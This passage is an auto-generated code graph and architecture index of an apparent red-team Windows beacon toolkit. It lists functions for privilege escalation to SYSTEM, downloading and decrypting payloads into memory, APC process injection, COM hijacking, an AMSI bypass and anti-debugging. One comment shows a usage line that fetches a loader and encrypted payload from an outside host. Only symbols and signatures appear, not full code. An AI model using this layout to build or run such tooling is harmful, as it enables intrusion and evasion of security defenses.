DWORD, DWORD, DWORD_PTR);"}, {"kind": "function", "line": 324, "name": "pWinHttpCloseHandle_fn", "signature": "pWinHttpCloseHandle_fn(hRequest);"}, {"kind": "function", "line": 340, "name": "pVirtualFree_fn", "signature": "pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);"}, {"kind": "function", "line": 443, "name": "int", "signature": "typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);"}, {"kind": "function", "line": 445, "name": "LPVOID", "signature": "typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);"}, {"kind": "function", "line": 509, "name": "InitializeObjectAttributes", "signature": "InitializeObjectAttributes(&ObjectAttributes, NULL, 0, NULL, NULL);"}, {"doc": "================================ IMPORTS DIRECTOS ================================", "kind": "variable", "line": 40, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 41, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "macro", "line": 33, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 48, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 70, "name": "InitializeObjectAttributes", "signature": "#define InitializeObjectAttributes(p, n, a, r, s)"}, {"kind": "macro", "line": 261, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 262, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 263, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 264, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 265, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 266, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 267, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "sudo.c", "kind": "module", "label": "sudo.c", "language": "c", "sha256": "d6aa6b0a7e0cd24c", "symbol_count": 29, "symbols": [{"kind": "struct", "line": 33, "name": "tagPROCESSENTRY32"}, {"kind": "struct", "line": 265, "name": "tagPROCESSENTRY32"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 32, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 264, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"kind": "function", "line": 45, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 58, "name": "go", "signature": "void go(char *args, int alen)"}, {"kind": "function", "line": 277, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 290, "name": "go", "signature": "void go(char *args, int alen)"}, {"kind": "function", "line": 60, "name": "BeaconPrintf", "signature": "BeaconPrintf(CALLBACK_OUTPUT, \"[SUDO][*] Iniciando escalada a SYSTEM mediante impersonación...\\n\");"}, {"doc": "Resolver APIs necesarias desde advapi32.dll", "kind": "function", "line": 80, "name": "BOOL", "signature": "typedef BOOL (WINAPI *pOpenProcessToken_t)(HANDLE, DWORD, PHANDLE);"}, {"kind": "function", "line": 83, "name": "PUCHAR", "signature": "typedef PUCHAR (WINAPI *pGetSidSubAuthorityCount_t)(PSID);"}, {"kind": "function", "line": 93, "name": "pCloseHandle", "signature": "pCloseHandle((HANDLE)hAdvapi32);"}, {"kind": "function", "line": 104, "name": "HANDLE", "signature": "typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);"}, {"kind": "function", "line": 109, "name": "LPVOID", "signature": "typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);"}, {"kind": "function", "line": 187, "name": "pGetTokenInformation", "signature": "pGetTokenInformation(hPrimaryToken, TokenUser, NULL, 0, &dwSize);"}, {"kind": "function", "line": 206, "name": "pVirtualFree", "signature": "pVirtualFree(pBuf, 0, MEM_RELEASE);"}, {"doc": "Símbolos garantizados en g_symbol_table", "kind": "variable", "line": 25, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 26, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 27, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 28, "name": "__imp_ImpersonateLoggedOnUser", "signature": "extern PVOID __imp_ImpersonateLoggedOnUser;"}, {"kind": "variable", "line": 29, "name": "__imp_RevertToSelf", "signature": "extern PVOID __imp_RevertToSelf;"}, {"doc": "Símbolos garantizados en g_symbol_table", "kind": "variable", "line": 257, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 258, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 259, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 260, "name": "__imp_ImpersonateLoggedOnUser", "signature": "extern PVOID __imp_ImpersonateLoggedOnUser;"}, {"kind": "variable", "line": 261, "name": "__imp_RevertToSelf", "signature": "extern PVOID __imp_RevertToSelf;"}, {"kind": "macro", "line": 20, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 30, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}, {"kind": "macro", "line": 262, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}]}], "type": "CodePropertyGraph", "version": "1.0"}
```

---

## Architecture Reference

### C (6 files)

#### `getsystem.c`
**Path:** `getsystem.c`

**Functions:**
- `my_stricmp` (line 43) `static int my_stricmp(const char* s1, const char* s2)`
- `go` (line 56) `void go(char *args, int alen)`
- `BeaconPrintf` (line 58) `BeaconPrintf(CALLBACK_OUTPUT, "[GETSYSTEM][*] Iniciando escalada a SYSTEM...\n");`
- `HANDLE` (line 78) `typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);` - *Resolver APIs de Toolhelp desde kernel32.dll*
- `BOOL` (line 79) `typedef BOOL (WINAPI *pProcess32First_t)(HANDLE, LPPROCESSENTRY32);`
- `PUCHAR` (line 85) `typedef PUCHAR (WINAPI *pGetSidSubAuthorityCount_t)(PSID);`
- `LPVOID` (line 87) `typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);`
- `pCloseHandle` (line 130) `pCloseHandle(hSnap);`
- `pGetTokenInformation` (line 164) `pGetTokenInformation(hPrimaryToken, TokenUser, NULL, 0, &dwSize);`
- `pVirtualFree` (line 179) `pVirtualFree(pBuf, 0, MEM_RELEASE);`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 20) `#define WIN32_LEAN_AND_MEAN`
- `TH32CS_SNAPPROCESS` (line 28) `#define TH32CS_SNAPPROCESS`

**Structs:**
- `tagPROCESSENTRY32` (line 31)

**Type_Aliases:**
- `dwSize` (line 30) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*

**Variables:**
- `__imp_LoadLibraryA` (line 25) `extern PVOID __imp_LoadLibraryA;` - *Solo símbolos que SÍ están en g_symbol_table estándar*
- `__imp_GetProcAddress` (line 26) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 27) `extern PVOID __imp_CloseHandle;`

#### `loader.c`
**Path:** `loader.c`

**Functions:**
- `my_stricmp` (line 92) `static int my_stricmp(const char *s1, const char *s2)` - *================================ FUNCIONES AUXILIARES ================================*
- `my_memcpy` (line 104) `static void* my_memcpy(void* dst, const void* src, size_t len)`
- `my_strcpy` (line 111) `static void my_strcpy(char* dst, const char* src)`
- `my_atoi` (line 117) `static int my_atoi(const char* str)`
- `ParseArgs` (line 126) `static void ParseArgs(const char* args, int alen,
                      char* host, int* port, ch...`
- `hookGetCommandLineW` (line 171) `LPWSTR hookGetCommandLineW()` - *================================ HOOKS ================================*
- `hookGetCommandLineA` (line 172) `LPSTR hookGetCommandLineA()`
- `hook__p___argv` (line 173) `char*** __cdecl hook__p___argv(void)`
- `hook__p___wargv` (line 174) `wchar_t*** __cdecl hook__p___wargv(void)`
- `hook__p___argc` (line 175) `int* __cdecl hook__p___argc(void)`
- `hook__wgetmainargs` (line 176) `int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless)`
- `hook__getmainargs` (line 182) `int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless)`
- `hookexit` (line 188) `int __cdecl hookexit(int status)`
- `hookExitProcess` (line 199) `void __stdcall hookExitProcess(UINT statuscode)`
- `masqueradeCmdline` (line 207) `void masqueradeCmdline()` - *================================ MASCARADA ================================*
- `GetNTHeaders` (line 304) `char* GetNTHeaders(char* pe_buffer)` - *================================ PE UTILS (SIN CAMBIOS NECESARIOS) ================================*
- `GetPEDirectory` (line 315) `IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)`
- `RepairIAT` (line 325) `BOOL RepairIAT(PVOID modulePtr)`
- `my_stricmp` (line 383) `my_stricmp(func_name, "exit") == 0 ||
                    my_stricmp(func_name, "_Exit") == 0 ||
...`
- `RunPE` (line 403) `DWORD WINAPI RunPE(LPVOID lpParameter)`
- `PELoader` (line 409) `void PELoader(char* data, DWORD datasize)`
- `GetData` (line 508) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...` - *================================ DESCARGA ================================*
- `DecryptAES` (line 701) `void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen)` - *================================ AES DECRYPT ================================*
- `go` (line 770) `void go(char *args, int alen)` - *================================ FUNCIÓN PRINCIPAL BOF ================================*
- `BeaconPrintf` (line 134) `BeaconPrintf(CALLBACK_OUTPUT, "[ParseArgs] raw=%s\n", buf);`
- `void` (line 194) `typedef void (WINAPI *pExitThread)(DWORD);`
- `int` (line 213) `typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);`
- `HLOCAL` (line 215) `typedef HLOCAL (WINAPI *pLocalAlloc)(UINT, SIZE_T);`
- `LPVOID` (line 227) `typedef LPVOID (WINAPI *pVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);` - *Resolver VirtualAlloc/Free*
- `BOOL` (line 228) `typedef BOOL (WINAPI *pVirtualFree)(LPVOID, SIZE_T, DWORD);`
- `pVirtualFree_fn` (line 240) `pVirtualFree_fn(sz_masqCmd_Widh, 0, MEM_RELEASE);`
- `pLocalFree_fn` (line 269) `pLocalFree_fn(poi_masqArgvW);`
- `entryPoint` (line 406) `entryPoint();`
- `NTSTATUS` (line 429) `typedef NTSTATUS (NTAPI *NtUnmapViewOfSection_t)(HANDLE, PVOID);`
- `NtUnmapViewOfSection` (line 432) `NtUnmapViewOfSection(NtCurrentProcess(), preferAddr);`
- `HANDLE` (line 439) `typedef HANDLE (WINAPI *pCreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);`
- `DWORD` (line 440) `typedef DWORD (WINAPI *pWaitForSingleObject)(HANDLE, DWORD);`
- `pWaitForSingleObject_fn` (line 496) `pWaitForSingleObject_fn(hThread, INFINITE);`
- `pCloseHandle_fn` (line 497) `pCloseHandle_fn(hThread);`
- `ep` (line 501) `ep();`
- `HINTERNET` (line 534) `typedef HINTERNET (WINAPI *pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);` - *Resolver todas las funciones*
- `pWinHttpCloseHandle_fn` (line 591) `pWinHttpCloseHandle_fn(hSession);`
- `pFreeLibrary_fn` (line 691) `pFreeLibrary_fn(hWinHttp);`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 20) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 47) `#define NT_SUCCESS(Status)`
- `NtCurrentProcess` (line 49) `#define NtCurrentProcess()`
- `PROV_RSA_AES` (line 64) `#define PROV_RSA_AES`
- `CRYPT_VERIFYCONTEXT` (line 66) `#define CRYPT_VERIFYCONTEXT`
- `CALG_SHA_256` (line 67) `#define CALG_SHA_256`
- `CALG_AES_256` (line 68) `#define CALG_AES_256`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 69) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 71) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 72) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 73) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 74) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 75) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 76) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_BASE_RELOCATION_ENTRY` (line 40)
- `_MODULEINFO` (line 52)
- `DATA` (line 35) - *================================ TIPOS MANUALES ================================*

**Type_Aliases:**
- `12` (line 39) `typedef struct _BASE_RELOCATION_ENTRY { WORD Offset : 12;`
- `NTSTATUS` (line 44) `typedef LONG NTSTATUS;`
- `lpBaseOfDll` (line 51) `typedef struct _MODULEINFO { LPVOID lpBaseOfDll;` - *define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)*
- `HCRYPTPROV` (line 57) `typedef ULONG_PTR HCRYPTPROV;`
- `HCRYPTHASH` (line 59) `typedef ULONG_PTR HCRYPTHASH;`
- `HCRYPTKEY` (line 60) `typedef ULONG_PTR HCRYPTKEY;`
- `HINTERNET` (line 61) `typedef void* HINTERNET;`
- `ALG_ID` (line 62) `typedef WORD ALG_ID;`
- `INTERNET_PORT` (line 63) `typedef WORD INTERNET_PORT;`

**Variables:**
- `__imp_LoadLibraryA` (line 29) `extern PVOID __imp_LoadLibraryA;` - *You should have received a copy of the icense along with Black Basalt Beacon BOF LazyLoader.  If not, see <https://lazyown.ct.ws/>. Copyright (c) LazyOwn RedTeam 2025. All rights reserved.  define WIN32_LEAN_AND_MEAN include <windows.h> include "beacon.h" ================================= Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin ================================= ================================ IMPORTS DIRECTOS ================================*
- `__imp_GetProcAddress` (line 30) `extern PVOID __imp_GetProcAddress;`

#### `loader2.c`
**Path:** `loader2.c`

**Functions:**
- `IsMemoryReadableSafe` (line 93) `static BOOLEAN IsMemoryReadableSafe(LPVOID ptr, SIZE_T size)` - *=============== SAFE MEMORY VALIDATION ===============*
- `CorrectedAPCBasedInjection` (line 128) `static BOOLEAN CorrectedAPCBasedInjection(DWORD target_pid, LPVOID shellcode, SIZE_T shellcode_size)` - *=============== CORRECTED APC-BASED INJECTION (NOT TRULY THREADLESS) ===============*
- `FunctionalCOMHijack` (line 226) `static BOOLEAN FunctionalCOMHijack()` - *=============== FUNCTIONAL COM HIJACKING WITH TRIGGER ===============*
- `EnhancedVectoredExceptionHandler` (line 319) `static LONG WINAPI EnhancedVectoredExceptionHandler(PEXCEPTION_POINTERS ExceptionInfo)` - *=============== ENHANCED VEH HANDLER WITH ANTI-DEBUGGING ===============*
- `EnhancedAMSIBypass` (line 379) `static BOOLEAN EnhancedAMSIBypass()` - *=============== ENHANCED AMSI BYPASS ===============*
- `EnhancedMemoryFluctuationWithAdvancedVEH` (line 421) `static BOOLEAN EnhancedMemoryFluctuationWithAdvancedVEH()` - *=============== ENHANCED MEMORY FLUCTUATION ===============*
- `main` (line 477) `int main(int argc, char* argv[])` - *=============== MAIN APPLICATION - FULLY CORRECTED ===============*
- `printf` (line 139) `printf("[*] APC-based injection attempt for PID %d\n", target_pid);` - *LIMITATION ACKNOWLEDGMENT: This is NOT truly "threadless" APC injection requires target threads to be in alertable state Many modern processes do not reliably enter alertable state*
- `fprintf` (line 147) `fprintf(stderr, "[!] Failed to open process PID %d (error: %lu)\n", target_pid, GetLastError());`
- `CloseHandle` (line 154) `CloseHandle(target_process);`
- `VirtualFreeEx` (line 195) `VirtualFreeEx(target_process, remote_shellcode, 0, MEM_RELEASE);`
- `strcat` (line 242) `strcat(dll_path, "\\malicious_com_trigger.dll");`
- `RegSetValueExA` (line 252) `RegSetValueExA(clsid_key, NULL, 0, REG_SZ, (BYTE*)"Microsoft Windows Media Player Plugin", 35);` - *Set description that sounds legitimate*
- `RegCloseKey` (line 257) `RegCloseKey(clsid_key);`
- `WriteFile` (line 291) `WriteFile(trigger_file, trigger_msg, strlen(trigger_msg), &bytes_written, NULL);`
- `strcpy` (line 307) `strcpy(g_com_state->RegistryPath, REGISTRY_KEY_SOFTWARE_CLASSES "CLSID\\" MALICIOUS_CLSID);`
- `ExitProcess` (line 365) `ExitProcess(0xC0000025);`
- `memcpy` (line 394) `memcpy(g_enhanced_amsi_bytes, (BYTE*)amsi_scan_buffer, 16);`
- `VirtualProtect` (line 409) `VirtualProtect(amsi_scan_buffer, 16, old_protection, &old_protection);`
- `FreeLibrary` (line 410) `FreeLibrary(amsi_dll);`
- `free` (line 466) `free(xor_key);` - *Cleanup on failure*
- `VirtualFree` (line 467) `VirtualFree(base_address, 0, MEM_RELEASE);`
- `FreeConsole` (line 486) `FreeConsole();`
- `Sleep` (line 590) `Sleep(3000);`
- `RemoveVectoredExceptionHandler` (line 598) `RemoveVectoredExceptionHandler(g_enhanced_veh_handler);`

**Macros:**
- `APC_TARGET_DLL` (line 25) `#define APC_TARGET_DLL`
- `REMOTE_THREADLESS_PORT` (line 26) `#define REMOTE_THREADLESS_PORT`
- `TRIGGER_FILE` (line 27) `#define TRIGGER_FILE`
- `MALICIOUS_CLSID` (line 30) `#define MALICIOUS_CLSID`
- `MALICIOUS_INTERFACE_IID` (line 31) `#define MALICIOUS_INTERFACE_IID`
- `REGISTRY_KEY_SOFTWARE_CLASSES` (line 32) `#define REGISTRY_KEY_SOFTWARE_CLASSES`
- `TRIGGER_CLASS` (line 33) `#define TRIGGER_CLASS`
- `VEH_EXCEPTION_CODE` (line 36) `#define VEH_EXCEPTION_CODE`
- `VEH_NONCONTINUABLE` (line 37) `#define VEH_NONCONTINUABLE`
- `VEH_SINGLE_STEP` (line 38) `#define VEH_SINGLE_STEP`

#### `loader_fluc.c`
**Path:** `loader_fluc.c`
**File Doc:** *define WIN32_LEAN_AND_MEAN include <windows.h> include "beacon.h"  ================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================*

**Functions:**
- `my_memcpy` (line 92) `static void* my_memcpy(void* d, const void* s, SIZE_T n)` - *================================ AUX CRT-FREE ================================*
- `my_stricmp` (line 93) `static int my_stricmp(const char* a, const char* b)`
- `VEH` (line 98) `static LONG CALLBACK VEH(PEXCEPTION_POINTERS p)` - *================================ VEH ================================*
- `InstallHook` (line 122) `static BOOL InstallHook(BYTE* target, LPVOID hook, BYTE* backup)` - *================================ TRAMPOLÍN + HOOK SLEEP ================================*
- `RemoveHook` (line 136) `static void RemoveHook(BYTE* target, BYTE* backup)`
- `HookedSleep` (line 143) `static void WINAPI HookedSleep(DWORD ms)`
- `GetNTHeaders` (line 173) `char* GetNTHeaders(char* pe_buffer)` - *================================ PE LOADER (YA LO TENÍAS) ================================*
- `GetPEDirectory` (line 183) `IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)`
- `RepairIAT` (line 192) `BOOL RepairIAT(PVOID modulePtr)`
- `RunPE` (line 242) `DWORD WINAPI RunPE(LPVOID lpParameter)`
- `PELoader` (line 248) `void PELoader(char* data, DWORD datasize)`
- `DecryptAES` (line 361) `void DecryptAES(char* data, DWORD* dataLen, char* key, DWORD keyLen)` - *================================ AES DECRYPT (YA LO TENÍAS) ================================*
- `GetData` (line 405) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...` - *================================ DOWNLOAD (YA LO TENÍAS) ================================*
- `ParseArgs` (line 494) `static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key, BOO...` - *================================ PARSER ARGS ================================*
- `go` (line 523) `void go(char *args, int alen)` - *================================ GO ================================*
- `BeaconPrintf` (line 105) `BeaconPrintf(CALLBACK_OUTPUT, "[VEH] AV en .text – descifrando y restaurando RX\n");`
- `LONG` (line 129) `typedef LONG (NTAPI *pNtFlush)(HANDLE, PVOID, ULONG);`
- `entryPoint` (line 245) `entryPoint();`
- `LPVOID` (line 256) `typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);`
- `BOOL` (line 257) `typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);`
- `HANDLE` (line 258) `typedef HANDLE (WINAPI *pCreateThread_t)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);`
- `DWORD` (line 259) `typedef DWORD (WINAPI *pWaitForSingleObject_t)(HANDLE, DWORD);`
- `NTSTATUS` (line 279) `typedef NTSTATUS (*NtUnmapViewOfSection_t)(HANDLE, PVOID);`
- `pVirtualFree_fn` (line 300) `pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);`
- `pWaitForSingleObject_fn` (line 350) `pWaitForSingleObject_fn(hThread, INFINITE);`
- `pCloseHandle_fn` (line 351) `pCloseHandle_fn(hThread);`
- `ep` (line 354) `ep();`
- `HINTERNET` (line 418) `typedef HINTERNET (*pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);`
- `pWinHttpCloseHandle_fn` (line 477) `cleanup: pWinHttpCloseHandle_fn(hRequest);`
- `int` (line 540) `typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);`
- `pMultiByteToWideChar_fn` (line 558) `pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, whost, len);`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 1) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 37) `#define NT_SUCCESS(Status)`
- `NtCurrentProcess` (line 39) `#define NtCurrentProcess()`
- `PROV_RSA_AES` (line 40) `#define PROV_RSA_AES`
- `CRYPT_VERIFYCONTEXT` (line 42) `#define CRYPT_VERIFYCONTEXT`
- `CALG_SHA_256` (line 43) `#define CALG_SHA_256`
- `CALG_AES_256` (line 44) `#define CALG_AES_256`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 45) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 47) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 48) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 49) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 50) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 51) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 52) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_MODULEINFO` (line 36)
- `DATA` (line 77) - *================================ TIPOS ================================*
- `SLEEP_HOOK` (line 78)
- `FLUX_CTX` (line 79)

**Type_Aliases:**
- `HINTERNET` (line 8) `typedef void* HINTERNET;` - *================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================*
- `HCRYPTPROV` (line 9) `typedef void* HCRYPTPROV;`
- `HCRYPTHASH` (line 10) `typedef void* HCRYPTHASH;`
- `HCRYPTKEY` (line 11) `typedef void* HCRYPTKEY;`
- `NTSTATUS` (line 12) `typedef ULONG NTSTATUS;`
- `ALG_ID` (line 13) `typedef WORD ALG_ID;`
- `LPCWSTR` (line 14) `typedef const wchar_t* LPCWSTR;`
- `LPWSTR` (line 15) `typedef wchar_t* LPWSTR;`
- `LPCSTR` (line 16) `typedef const char* LPCSTR;`
- `LPSTR` (line 17) `typedef char* LPSTR;`
- `LONG` (line 18) `typedef long LONG;`
- `DWORD` (line 19) `typedef unsigned long DWORD;`
- `WORD` (line 20) `typedef unsigned short WORD;`
- `LPVOID` (line 21) `typedef void* LPVOID;`
- `HANDLE` (line 22) `typedef void* HANDLE;`
- `BOOL` (line 23) `typedef int BOOL;`
- `UINT` (line 24) `typedef unsigned int UINT;`
- `DWORD_PTR` (line 25) `typedef unsigned long long DWORD_PTR;`
- `LPDWORD` (line 26) `typedef DWORD* LPDWORD;`
- `LPBYTE` (line 27) `typedef BYTE* LPBYTE;`
- `LPCVOID` (line 28) `typedef const void* LPCVOID;`
- `HINTERNET` (line 29) `typedef void* HINTERNET;`
- `HCRYPTPROV` (line 30) `typedef void* HCRYPTPROV;`
- `HCRYPTHASH` (line 31) `typedef void* HCRYPTHASH;`
- `HCRYPTKEY` (line 32) `typedef void* HCRYPTKEY;`
- `NTSTATUS` (line 33) `typedef ULONG NTSTATUS;`
- `ALG_ID` (line 34) `typedef WORD ALG_ID;`
- `LPDWORD_PTR` (line 35) `typedef DWORD_PTR* LPDWORD_PTR;`
- `lpBaseOfDll` (line 36) `typedef struct _MODULEINFO { LPVOID lpBaseOfDll;`

**Variables:**
- `__imp_LoadLibraryA` (line 57) `extern PVOID __imp_LoadLibraryA;` - *================================ IMPORTS DIRECTOS (BOF) ================================*
- `__imp_GetProcAddress` (line 58) `extern PVOID __imp_GetProcAddress;`
- `__imp_VirtualAlloc` (line 59) `extern PVOID __imp_VirtualAlloc;`
- `__imp_VirtualFree` (line 60) `extern PVOID __imp_VirtualFree;`
- `__imp_VirtualProtect` (line 61) `extern PVOID __imp_VirtualProtect;`
- `__imp_Sleep` (line 62) `extern PVOID __imp_Sleep;`
- `__imp_CreateThread` (line 63) `extern PVOID __imp_CreateThread;`
- `__imp_WaitForSingleObject` (line 64) `extern PVOID __imp_WaitForSingleObject;`
- `__imp_CloseHandle` (line 65) `extern PVOID __imp_CloseHandle;`
- `__imp_MultiByteToWideChar` (line 66) `extern PVOID __imp_MultiByteToWideChar;`
- `__imp_WideCharToMultiByte` (line 67) `extern PVOID __imp_WideCharToMultiByte;`
- `__imp_LocalAlloc` (line 68) `extern PVOID __imp_LocalAlloc;`
- `__imp_LocalFree` (line 69) `extern PVOID __imp_LocalFree;`
- `__imp_RtlZeroMemory` (line 70) `extern PVOID __imp_RtlZeroMemory;`
- `__imp_RtlCopyMemory` (line 71) `extern PVOID __imp_RtlCopyMemory;`
- `__imp_GetCurrentProcess` (line 72) `extern PVOID __imp_GetCurrentProcess;`

#### `shellcodeloader.c`
**Path:** `shellcodeloader.c`

**Functions:**
- `my_memcpy` (line 123) `static void* my_memcpy(void* dst, const void* src, size_t len)` - *================================ FUNCIONES AUXILIARES ================================*
- `my_strlen` (line 129) `static int my_strlen(const char* str)`
- `my_atoi` (line 135) `static int my_atoi(const char* str)`
- `ParseArgs` (line 144) `static void ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...`
- `HashStringFowlerNollVoVariant1aA` (line 185) `ULONG HashStringFowlerNollVoVariant1aA(LPCSTR String)` - *================================ HASHING FNV-1a ================================*
- `HashStringFowlerNollVoVariant1aW` (line 193) `ULONG HashStringFowlerNollVoVariant1aW(LPCWSTR String)`
- `_GetModuleHandle` (line 206) `HMODULE _GetModuleHandle(ULONG dllHash)` - *================================ RESOLUCIÓN MANUAL DE MÓDULOS Y FUNCIONES ================================*
- `_GetProcAddress` (line 222) `FARPROC _GetProcAddress(HMODULE dllBase, ULONG funcHash)`
- `GetData` (line 268) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...` - *define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY 0 define WINHTTP_NO_PROXY_NAME NULL define WINHTTP_NO_PROXY_BYPASS NULL define WINHTTP_NO_REFERER NULL define WINHTTP_DEFAULT_ACCEPT_TYPES NULL define WINHTTP_NO_ADDITIONAL_HEADERS NULL define WINHTTP_NO_REQUEST_DATA NULL*
- `findMemoryHole` (line 392) `UINT_PTR findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)` - *================================ BÚSQUEDA DE MEMORY HOLE ================================*
- `go` (line 419) `void go(char *args, int alen)` - *================================ FUNCIÓN PRINCIPAL ================================*
- `NTSTATUS` (line 246) `typedef NTSTATUS (NTAPI* typeNtOpenProcess)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PCLIENT_ID);` - *================================ TIPOS DE NTAPI ================================*
